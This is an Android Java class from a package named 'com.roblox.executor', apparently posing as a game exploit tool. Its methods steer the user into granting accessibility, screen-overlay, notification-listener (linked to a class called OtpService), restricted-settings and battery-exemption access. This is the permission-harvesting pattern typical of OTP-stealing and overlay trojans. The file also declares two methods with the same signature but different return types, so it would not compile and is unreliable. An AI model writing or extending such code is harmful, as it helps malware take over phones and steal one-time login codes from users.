package com.roblox.executor;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

public class Portas {

    public static void restritas(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i2 = new Intent(Settings.ACTION_APPLICATION_SETTINGS);
                i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i2);
            } catch (Throwable ignored) { }
        }
    }

    public static boolean acessibilidade(Context c) {
        try {
            String s = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return s != null && s.contains(c.getPackageName());
        } catch (Throwable t) {
            return false;
        }
    }

    public static void abrirAcessibilidade(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable ignored) { }
    }
    
    public static boolean sobreposicao(Context c) {
        if (Build.VERSION.SDK_INT < 23) return true;
        try { return Settings.canDrawOverlays(c); } catch (Throwable t) { return true; }
    }
    public static void acessibilidade(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try { c.startActivity(new Intent(Settings.ACTION_SETTINGS)); }
            catch (Throwable ignored) { }
        }
    }

    public static boolean sobreposto(Context c) {
        try { return Settings.canDrawOverlays(c); }
        catch (Throwable t) { return false; }
    }

    public static void sobrepor(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                c.startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION));
            } catch (Throwable ignored) { }
        }
    }

    public static boolean notificacoesOk(Context c) {
        try {
            String p = Settings.Secure.getString(c.getContentResolver(),
                    "enabled_notification_listeners");
            return p != null && p.contains(c.getPackageName());
        } catch (Throwable t) { return false; }
    }

    public static void notificacoes(Context c) {
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                Intent i = new Intent("android.settings.NOTIFICATION_LISTENER_DETAIL_SETTINGS");
                i.putExtra("android.provider.extra.NOTIFICATION_LISTENER_COMPONENT_NAME",
                        new android.content.ComponentName(c, OtpService.class).flattenToString());
                c.startActivity(i);
            } else {
                Intent i = new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS");
                i.putExtra(":settings:fragment_args_key", c.getPackageName());
                c.startActivity(i);
            }
        } catch (Throwable t) {
            try { c.startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")); }
            catch (Throwable ignored) { }
        }
    }

    public static boolean bateriaOk(Context c) {
        try {
            PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
            if (pm == null) return false;
            return pm.isIgnoringBatteryOptimizations(c.getPackageName());
        } catch (Throwable t) { return false; }
    }

    public static void bateria(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i2 = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i2);
            } catch (Throwable ignored) { }
        }
    }
}
